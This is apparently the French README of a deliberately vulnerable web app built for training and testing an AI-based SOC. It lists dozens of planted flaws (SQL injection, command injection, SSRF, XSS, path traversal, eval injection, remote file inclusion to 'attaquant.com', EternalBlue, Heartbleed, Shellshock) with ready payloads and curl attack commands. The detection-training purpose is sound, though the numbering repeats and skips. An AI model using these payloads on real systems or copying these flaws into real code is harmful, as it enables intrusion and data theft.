# 🔴 Vulnérabilités Intentionnelles - FileTransferLike

⚠️ **ATTENTION**: Cette application contient des vulnérabilités INTENTIONNELLES à des fins de formation et de test SOC. **NE JAMAIS DÉPLOYER EN PRODUCTION**.

## Liste des Vulnérabilités Implémentées

### 15. **DistCC RCE** (CVE-2004-2687)
- **Localisation**: Port 3632 ouvert sur le conteneur
- **Impact**: Exécution de code à distance (RCE) sans authentification
- **Exploitation**: Utilisation du protocole DistCC pour exécuter des commandes shell arbitraires sur le serveur de compilation.

### 16. **Redis Non Protégé** (CWE-306)
- **Localisation**: Port 6379 sans mot de passe
- **Impact**: Accès complet à la base de données, possibilité d'écriture de fichiers (SSH keys/Cron)
- **Exploitation**: Connexion directe via client Redis ou Telnet, commande `CONFIG SET` pour écrire des fichiers ou `FLUSHALL`.

### 17. **Samba SMBv1** (CVE-2017-0144 / EternalBlue)
- **Localisation**: Port 445 avec protocole NT1 (SMBv1) activé
- **Impact**: RCE critique (WannaCry vector), DoS
- **Exploitation**: Exploits de corruption de mémoire SMBv1 buffer overflow.

### 18. **SNMP Public Community** (CWE-160)
- **Localisation**: Port 161/UDP, communauté 'public'
- **Impact**: Divulgation d'informations système (OS, processus, interfaces)
- **Exploitation**: `snmpwalk -v 2c -c public target_ip` pour énumérer la configuration système.

### 19. **Telnet (Texte Clair)** (CWE-319)
- **Localisation**: Port 23
- **Impact**: Sniffing d'identifiants, pas de chiffrement
- **Exploitation**: Interception de trafic réseau (Wireshark) pour voler les logins.

### 20. **Heartbleed** (CVE-2014-0160)
- **Localisation**: OpenSSL 1.0.1f compilé manuellement
- **Impact**: Fuite de mémoire serveur (clés privées, sessions)
- **Exploitation**: Envoi de requête Heartbeat malformée pour lire 64KB de mémoire vive.

### 21. **Shellshock** (CVE-2014-6271)
- **Localisation**: Variable d'environnement injectée et bash vulnérable
- **Impact**: Exécution de commandes via variables d'environnement
- **Exploitation**: Injection de `() { :;}; echo vulnerable` dans les en-têtes HTTP ou variables SSH.

### 1. **Clé Secrète Faible** (CWE-798)
- **Localisation**: `app.secret_key = 'super_secret_key_123'`
- **Impact**: Prédiction de sessions, usurpation d'identité
- **Exploitation**: Déchiffrer les cookies de session Flask

### 2. **Mode Debug Activé en Production** (CWE-489)
- **Localisation**: `app.config['DEBUG'] = True`
- **Impact**: Divulgation d'informations sensibles, exécution de code
- **Exploitation**: Accès au débogueur interactif Werkzeug

### 3. **Injection SQL** (CWE-89)
- **Localisation**: Route `/login` - Concaténation directe de strings
- **Impact**: Lecture/modification de base de données, bypass d'authentification
- **Exploitation**: 
  ```
  username: admin' OR '1'='1' --
  password: n'importe quoi
  ```

### 4. **Divulgation d'Informations Sensibles** (CWE-209)
- **Localisation**: Messages d'erreur détaillés dans `/login`
- **Impact**: Révélation de la structure de la base de données
- **Exploitation**: Erreurs SQL affichent les requêtes complètes

### 5. **Politique de Mot de Passe Faible** (CWE-521)
- **Localisation**: Route `/register` - Aucune validation
- **Impact**: Comptes facilement compromissables
- **Exploitation**: Créer un compte avec mot de passe "1"

### 6. **Stockage de Mots de Passe en Clair** (CWE-256)
- **Localisation**: Base de données - Passwords non hachés
- **Impact**: Compromission totale en cas de fuite
- **Exploitation**: Accès direct à la DB pour voir tous les mots de passe

### 7. **Path Traversal** (CWE-22)
- **Localisation**: Route `/upload` - Paramètre `custom_filename`
- **Impact**: Écriture de fichiers n'importe où sur le système
- **Exploitation**: 
  ```
  custom_filename: ../../../etc/malicious.txt
  ```

### 8. **Upload de Fichiers Non Restreint** (CWE-434)
- **Localisation**: Aucune validation du type de fichier
- **Impact**: Upload de webshells, fichiers malveillants
- **Exploitation**: Uploader un fichier .php, .sh, .exe

### 9. **Insecure Direct Object Reference (IDOR)** (CWE-639)
- **Localisation**: Route `/file/<file_id>`
- **Impact**: Accès à des fichiers d'autres utilisateurs
- **Exploitation**: 
  ```
  GET /file/1
  GET /file/2  (fichiers d'autres utilisateurs)
  ```

### 10. **Injection de Commandes** (CWE-78)
- **Localisation**: Route `/ping`
- **Impact**: Exécution de commandes système arbitraires
- **Exploitation**:
  ```
  /ping?host=localhost; cat /etc/passwd
  /ping?host=localhost && whoami
  ```

### 11. **Server-Side Request Forgery (SSRF)** (CWE-918)
- **Localisation**: Route `/fetch`
- **Impact**: Accès au réseau interne, scan de ports
- **Exploitation**:
  ```
  /fetch?url=http://localhost:8000/debug/users
  /fetch?url=file:///etc/passwd
  ```

### 12. **Cross-Site Scripting (XSS)** (CWE-79)
- **Localisation**: Route `/search` - Reflected XSS
- **Impact**: Vol de cookies, redirection malveillante
- **Exploitation**:
  ```
  /search?q=<script>alert(document.cookie)</script>
  ```

### 13. **Endpoint de Debug Exposé** (CWE-215)
- **Localisation**: Route `/debug/users`
- **Impact**: Divulgation de tous les utilisateurs et mots de passe
- **Exploitation**: `GET /debug/users` (aucune auth requise)

### 14. **Contrôle d'Accès Manquant** (CWE-862)
- **Localisation**: Route `/admin`
- **Impact**: Accès aux fonctions admin sans privilèges
- **Exploitation**: N'importe quel utilisateur connecté peut accéder

### 15. **Mass Assignment / Privilege Escalation** (CWE-915)
- **Localisation**: Route `/profile/update`
- **Impact**: Élévation de privilèges, modification du rôle
- **Exploitation**:
  ```json
  POST /profile/update
  {"role": "admin", "api_key": "new_key"}
  ```

### 16. **Exposition du Service** (CWE-200)
- **Localisation**: `app.run(debug=True, host='0.0.0.0')`
- **Impact**: Application accessible depuis l'extérieur en mode debug
- **Exploitation**: Accès au debugger depuis n'importe quelle IP

### 17. **Désérialisation Non Sécurisée (Pickle)** (CWE-502)
- **Localisation**: Route `/deserialize`
- **Impact**: Exécution de code à distance (RCE)
- **Exploitation**: Envoyer un objet Python malveillant sérialisé

### 18. **XXE Injection** (CWE-611)
- **Localisation**: Route `/parse_xml`
- **Impact**: Divulgation de fichiers locaux, SSRF
- **Exploitation**: Envoyer un XML avec des entités externes définies

### 19. **Command Injection (Subprocess)** (CWE-78)
- **Localisation**: Route `/execute`
- **Impact**: RCE immédiat
- **Exploitation**: `command=id`

### 20. **IDOR Profil Utilisateur** (CWE-639)
- **Localisation**: Route `/api/user/<id>/profile`
- **Impact**: Fuite de données personnelles
- **Exploitation**: Itérer sur les ID utilisateurs

### 21. **Injection SQL Arbitraire** (CWE-89)
- **Localisation**: Route `/db/query`
- **Impact**: Contrôle total de la DB
- **Exploitation**: Envoyer une requête SQL brute en JSON

### 22. **Gestion de Session Faible** (CWE-384)
- **Localisation**: Route `/api/session/hijack`
- **Impact**: Vol de session
- **Exploitation**: Tokens prédictibles générés par `random`

### 23. **Upload et Exécution** (CWE-434)
- **Localisation**: Route `/upload/exec`
- **Impact**: RCE
- **Exploitation**: Upload de script + exécution directe

### 24. **Logs Sensibles** (CWE-532)
- **Localisation**: Route `/api/log/sensitive`
- **Impact**: Fuite de secrets dans les logs
- **Exploitation**: Lire `/tmp/app_debug.log`

### 25. **SSRF Proxy** (CWE-918)
- **Localisation**: Route `/proxy`
- **Impact**: Scan réseau interne
- **Exploitation**: `?url=http://localhost:22`

### 26. **Remote File Inclusion (RFI)** (CWE-98)
- **Localisation**: Route `/include`
- **Impact**: Exécution de code remote ou lecture de fichier
- **Exploitation**: `?file=http://attaquant.com/mal.py`

### 27. **Désérialisation JSON** (CWE-502)
- **Localisation**: Route `/deserialize/json`
- **Impact**: RCE potentiel selon le parser
- **Exploitation**: Payloads JSON malveillants

### 28. **Mots de passe Faibles Autorisés** (CWE-521)
- **Localisation**: Route `/register/weak`
- **Impact**: Bruteforce facile
- **Exploitation**: Enregistrer un admin avec mdp "1"

### 29. **Bypass Authentification** (CWE-287)
- **Localisation**: Route `/auth/bypass`
- **Impact**: Connexion sans mot de passe
- **Exploitation**: `username=admin' --`

### 30. **Open Redirect** (CWE-601)
- **Localisation**: Route `/redir/open`
- **Impact**: Phishing
- **Exploitation**: `?next=http://evil.com`

### 31. **Privilege Escalation** (CWE-269)
- **Localisation**: Route `/admin/grant`
- **Impact**: Devenir admin sans droit
- **Exploitation**: `user=moi`

### 32. **Timing Attack** (CWE-208)
- **Localisation**: Route `/timing/check`
- **Impact**: Découverte de secrets
- **Exploitation**: Mesurer le temps de réponse pour deviner le PIN

### 33. **Crypto Faible (DES)** (CWE-327)
- **Localisation**: Route `/crypto/weak`
- **Impact**: Déchiffrement facile
- **Exploitation**: Craquer la clé 8 bytes

### 34. **Verbose Error Messages** (CWE-209)
- **Localisation**: Route `/error/verbose`
- **Impact**: Fuite de stacktrace
- **Exploitation**: Provoquer une erreur (div par zero)

### 35. **Eval Injection** (CWE-95)
- **Localisation**: Route `/calc`
- **Impact**: RCE
- **Exploitation**: `expr=__import__('os').system('id')`

### 36. **Exec Injection** (CWE-95)
- **Localisation**: Route `/serialize/exec`
- **Impact**: RCE
- **Exploitation**: Code python arbitraire

### 37. **Mass Assignment** (CWE-915)
- **Localisation**: Route `/profile/update/mass`
- **Impact**: Modification de champs protégés
- **Exploitation**: Modifier `role` ou `credits`

### 38. **SQL Injection (Search)** (CWE-89)
- **Localisation**: Route `/search/inject`
- **Impact**: Dump de la base
- **Exploitation**: `?q=' OR '1'='1`

### 39. **Auth en Clair** (CWE-319)
- **Localisation**: Route `/api/auth/insecure`
- **Impact**: Interception d'identifiants
- **Exploitation**: Sniffing réseau

### 40. **Validation Client-Side Uniquement** (CWE-602)
- **Localisation**: Route `/validate/client`
- **Impact**: Bypass de sécurité
- **Exploitation**: Envoyer des données brutes sans passer par le JS

### 41. **Admin sans Auth** (CWE-284)
- **Localisation**: Route `/api/admin/settings`
- **Impact**: Modification de config
- **Exploitation**: Accès direct

### 42. **File Download Traversal** (CWE-22)
- **Localisation**: Route `/file/download/any`
- **Impact**: Lecture de fichiers système
- **Exploitation**: `?path=../../../../etc/passwd`

### 43. **Mode ECB (Crypto)** (CWE-327)
- **Localisation**: Route `/cipher/mode`
- **Impact**: Patterns visibles dans le chiffré
- **Exploitation**: Analyse cryptographique visuelle

### 44. **Action Critique Non Loggée** (CWE-778)
- **Localisation**: Route `/action/unlogged`
- **Impact**: Non-répudiation impossible
- **Exploitation**: Actions invisibles pour le SOC

### 45. **IDOR Contenu Fichier** (CWE-639)
- **Localisation**: Route `/file/<id>/content`
- **Impact**: Lecture de fichiers privés
- **Exploitation**: Enumeration d'ID

### 46. **JSON Injection** (CWE-74)
- **Localisation**: Route `/api/json/concat`
- **Impact**: Modification de structure JSON
- **Exploitation**: `?name=", "role": "admin"`

### 47. **Unsafe URL Params** (CWE-20)
- **Localisation**: Route `/navigate/param`
- **Impact**: Redirection / Injection
- **Exploitation**: Caractères spéciaux non encodés

### 48. **Missing CSP** (CWE-1021)
- **Localisation**: Route `/page/no-csp`
- **Impact**: XSS facilité
- **Exploitation**: Injection de scripts externes

### 49. **Race Condition (Crédits)** (CWE-362)
- **Localisation**: Route `/credit/add`
- **Impact**: Duplication d'argent
- **Exploitation**: Requêtes parallèles rapides

### 50. **Null Byte Injection** (CWE-626)
- **Localisation**: Route `/file/read`
- **Impact**: Bypass filtre d'extension
- **Exploitation**: `?name=secret.py%00.txt`

### 51. **MD5 Hashing** (CWE-327)
- **Localisation**: Route `/crypto/md5`
- **Impact**: Collisions, crack rapide
- **Exploitation**: Rainbow tables

### 52. **Missing HTTPS** (CWE-319)
- **Localisation**: Route `/api/sensitive`
- **Impact**: Interception
- **Exploitation**: Man-in-the-Middle

### 53. **Unsafe Reflection** (CWE-470)
- **Localisation**: Route `/reflect/call`
- **Impact**: Exécution de code
- **Exploitation**: Appeler `os.system`

### 54. **Integer Overflow** (CWE-190)
- **Localisation**: Route `/calc/math`
- **Impact**: Erreurs logiques, crash
- **Exploitation**: Grands nombres négatifs

### 55. **Session Fixation** (CWE-384)
- **Localisation**: Route `/session/fixed`
- **Impact**: Vol de compte
- **Exploitation**: Définir le SID de la victime

### 56-65. **Vulnérabilités Ciblées DAST (ZAP)**
- **Headers Manquants**: Pas de HSTS, X-Frame, CSP (V56)
- **CORS Permissif**: `Access-Control-Allow-Origin: *` (V57)
- **Cookies Insecure**: Pas de Secure/HttpOnly (V58)
- **HTML Comments**: Fuite de secrets dans le code source (V59)
- **Stored XSS**: Dans le guestbook (V60)
- **Cache Poisoning**: Sur données sensibles (V61)
- **Basic Auth HTTP**: Sans chiffrement (V62)
- **Backup File**: `/app.py.bak` accessible (V63)
- **SQLi Header**: Injection via User-Agent (V64)
- **Reflected XSS**: Via URL Path (V65)

### 78-80. **Vulnérabilités Avancées & Infrastructure**
- **Unrestricted Upload**: Bypass MIME types (V78)
- **Clickjacking**: Endpoint dédié sans protection frame (V79)
- **HTTP Parameter Pollution**: Paramètres dupliqués (V80)

## Scénarios de Test pour IA SOC

### Scénario 1: Détection d'Injection SQL
1. Tentatives multiples de login avec payloads SQL
2. Patterns suspects dans les logs: `'OR'`, `--`, `UNION SELECT`
3. Priorité: **CRITIQUE**

### Scénario 2: Scan de Vulnérabilités
1. Détection de scans nmap/nikto
2. Requêtes vers endpoints inhabituels (/debug/*, /admin)
3. Priorité: **MOYENNE**

### Scénario 3: Exploitation SSRF
1. Requêtes vers IPs internes (192.168.x.x, 127.0.0.1)
2. Accès à des services non publics
3. Priorité: **HAUTE**

### Scénario 4: Upload de Fichiers Malveillants
1. Upload de fichiers .sh, .php avec contenu suspect
2. Tentatives de path traversal (../)
3. Priorité: **HAUTE**

### Scénario 5: Tentatives d'Élévation de Privilèges
1. Requêtes POST vers /profile/update avec "role": "admin"
2. Accès non autorisé à /admin
3. Priorité: **CRITIQUE**

## Utilisation pour Tests SOC

```bash
# 1. Lancer l'architecture
cd Conteneur_Architecture
docker compose up --build

# 2. Se connecter à un PC client
docker exec -it pc1 bash

# 3. Tester les vulnérabilités
# SQL Injection
curl -X POST http://getmynote-server:8000/login \
  -d "username=admin' OR '1'='1' --&password=test"

# Command Injection
curl "http://getmynote-server:8000/ping?host=localhost;whoami"

# XSS
curl "http://getmynote-server:8000/search?q=<script>alert('XSS')</script>"

# SSRF
curl "http://getmynote-server:8000/fetch?url=http://localhost:8000/debug/users"

# 4. L'IA SOC devrait détecter et prioriser ces attaques
```

## Métriques de Priorisation pour l'IA

| Vulnérabilité | Sévérité CVSS | Impact | Priorité SOC |
|---------------|---------------|---------|--------------|
| SQL Injection | 9.8 | Critique | P1 |
| Command Injection | 9.8 | Critique | P1 |
| Privilege Escalation | 8.8 | Haute | P1 |
| SSRF | 8.6 | Haute | P2 |
| XSS | 7.2 | Moyenne | P2 |
| IDOR | 7.5 | Haute | P2 |
| Upload Non Restreint | 8.1 | Haute | P2 |
| Info Disclosure | 5.3 | Moyenne | P3 |

---
**Date de création**: Janvier 2026  
**Contexte**: Projet M2 - SOC IA
